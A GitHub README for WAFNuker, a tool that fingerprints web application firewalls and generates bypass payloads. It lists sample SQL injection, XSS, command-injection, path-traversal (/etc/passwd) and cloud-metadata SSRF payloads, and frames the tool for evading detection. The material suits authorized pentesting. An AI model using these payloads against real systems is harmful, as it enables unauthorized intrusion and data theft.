![WAFNuker](https://img.shields.io/badge/WAFNuker-v1.0-red?style=for-the-badge&logo=shield&logoColor=white)
![Python](https://img.shields.io/badge/Python-3.8+-blue?style=for-the-badge&logo=python&logoColor=white)
![License](https://img.shields.io/badge/License-MIT-green?style=for-the-badge)
![Made By](https://img.shields.io/badge/Made%20By-b0dj0x-purple?style=for-the-badge&logo=github&logoColor=white)

<div align="center">

```
████   ███  ████    ███  ███  █   █   
█░░░█ █ ░░█ █░░░█    █░░█ ░░█  █ █ ░  
████░░█░ ░█░█░░░█░   █░░█░ ░█░  █ ░ ░ 
█░░░█ █░░ █░█░░ █░█  █░░█░░ █░░█ █ ░  
████░░ ███ ░████ ░░██ ░░ ███ ░█ ░ █   
 ░░░░ ░ ░░░ ░░░░░ ░ ░░ ░  ░░░ ░░ ░ ░  
  ░░░░   ░░░  ░░░░   ░░    ░░░  ░   ░  
```

**WAF Detection + Bypass Payload Generator**

*Fingerprint WAFs and generate bypass payloads for SQLi, XSS, CMDi, LFI, SSRF*

[![Twitter](https://img.shields.io/badge/Twitter-b0dj0x-1DA1F2?style=flat-square&logo=twitter&logoColor=white)](https://x.com/b0dj0x)
[![GitHub](https://img.shields.io/badge/GitHub-b0dj0x-181717?style=flat-square&logo=github&logoColor=white)](https://github.com/b0dj0x)
[![Website](https://img.shields.io/badge/Website-b0dj0x.cc-00ff88?style=flat-square)](https://b0dj0x.cc)

</div>

---

## What is WAFNuker?

WAFNuker is a **WAF detection and bypass payload generator** for bug bounty hunters and pentesters. It fingerprints 16+ WAFs and generates targeted bypass payloads for each.

### Features

- **16+ WAF fingerprints** — Cloudflare, AWS WAF, Azure Front Door, Akamai, Imperva, F5 BIG-IP, Sucuri, ModSecurity, Barracuda, Wordfence, FortiWeb, Radware, Reblaze, Cerber, DenyAll, NetScaler
- **Bypass payload generation** — WAF-specific payloads for SQLi, XSS, CMDi, LFI, SSRF
- **Protection testing** — test if WAF actually blocks attack payloads
- **Rich terminal UI** — color-coded results with confidence ratings
- **JSON export** — full results for reports

---

## Installation

```bash
git clone https://github.com/b0dj0x/wafnuker.git
cd wafnuker
pip install -r requirements.txt
```

---

## Usage

### Detect WAF
```bash
python3 wafnuker.py https://target.com
```

### Generate bypass payloads
```bash
python3 wafnuker.py https://target.com --bypass
python3 wafnuker.py https://target.com --bypass --type sqli
python3 wafnuker.py https://target.com --bypass --type xss
```

### Export
```bash
python3 wafnuker.py https://target.com --bypass --export
```

---

## Supported WAFs

| WAF | Detection Method |
|-----|-----------------|
| Cloudflare | cf-ray, __cfduid, cf_clearance headers |
| AWS WAF | x-amzn-requestid, x-amzn-waf, cloudfront |
| Azure Front Door | x-azure-ref, x-msedge-ref |
| Akamai | x-akamai-transformed, akamaighost |
| Imperva | x-iinfo, incapsula headers |
| F5 BIG-IP | bigip, f5 headers |
| Sucuri | x-sucuri-id, sucuri cache |
| ModSecurity | mod_security body patterns |
| Barracuda | barracuda body patterns |
| Wordfence | x-wordfence header |
| FortiWeb | x-fortiweb header |
| Radware | x-radware header |
| Reblaze | x-reblaze header |
| Cerber | cerber body patterns |
| DenyAll | x-denyall header |
| NetScaler | ns_af, x-nsc headers |

---

## Payload Types

### SQL Injection (30+ payloads)
```
' OR '1'='1' --
' OR '1'='1' /*
admin' --
' UNION SELECT NULL--
' AND SLEEP(5)--
'; WAITFOR DELAY '0:0:5'--
' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--
```

### XSS (30+ payloads)
```
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
"><script>alert(1)</script>
';alert(1)//
<iframe src="javascript:alert(1)">
<script>eval(atob("YWxlcnQoMSk="))</script>
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>
```

### Command Injection (30+ payloads)
```
; whoami
| whoami
|| whoami
&& whoami
$(whoami)
`whoami`
; cat /etc/passwd
; python -c 'import os;os.system("id")'
```

### Path Traversal (20+ payloads)
```
../../../etc/passwd
....//....//....//etc/passwd
..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
```

### SSRF (20+ payloads)
```
http://127.0.0.1
http://localhost
http://[::1]
http://0x7f000001
http://169.254.169.254/latest/meta-data/
http://metadata.google.internal/
gopher://127.0.0.1:6379/_INFO
```

---

## Example Output

```
Target: https://target.com

Detecting WAF...
Target Information
╭──────────────────────┬──────────────────────────╮
│ Property             │ Value                    │
├──────────────────────┼──────────────────────────┤
│ Status               │ 200                      │
│ Server               │ cloudflare               │
│ Cookies              │ __cfduid, cf_clearance   │
╰──────────────────────┴──────────────────────────╯

WAF Detected
╭──────────────────────┬────────────┬────────────────────╮
│ WAF                  │ Confidence │ Reasons            │
├──────────────────────┼────────────┼────────────────────┤
│ Cloudflare           │ HIGH       │ Header: cf-ray... │
╰──────────────────────┴────────────┴────────────────────╯

WAF Protection Test
╭──────────────────────┬────────────────────────────────┬──────────┬────────────╮
│ Test                 │ Payload                        │ Status   │ Blocked?   │
├──────────────────────┼────────────────────────────────┼──────────┼────────────┤
│ SQL Injection        │ ' OR '1'='1                    │ 403      │ YES        │
│ XSS                  │ <script>alert(1)</script>      │ 403      │ YES        │
│ Command Injection    │ ; whoami                       │ 200      │ NO         │
│ Path Traversal       │ ../../../etc/passwd            │ 403      │ YES        │
╰──────────────────────┴────────────────────────────────┴──────────┴────────────╯
```

---

## When to Use

- **Bug Bounty** — Bypass WAF to report SQLi/XSS vulnerabilities
- **Pentesting** — Bypass WAF protection during engagement
- **Red Team** — Evade detection during operations
- **CTF** — Solve WAF bypass challenges

---

## Disclaimer

This tool is for **authorized security testing and educational purposes only**. Unauthorized access to computer systems is illegal.

---

## Author

**b0dj0x** — Bug Bounty Hunter · OSINT Researcher · Red Team

- 🌐 [b0dj0x.cc](https://b0dj0x.cc)
- 🐙 [github.com/b0dj0x](https://github.com/b0dj0x)
- 🐦 [@b0dj0x](https://x.com/b0dj0x)

---

<div align="center">

**Made with by [b0dj0x](https://b0dj0x.cc)**

</div>
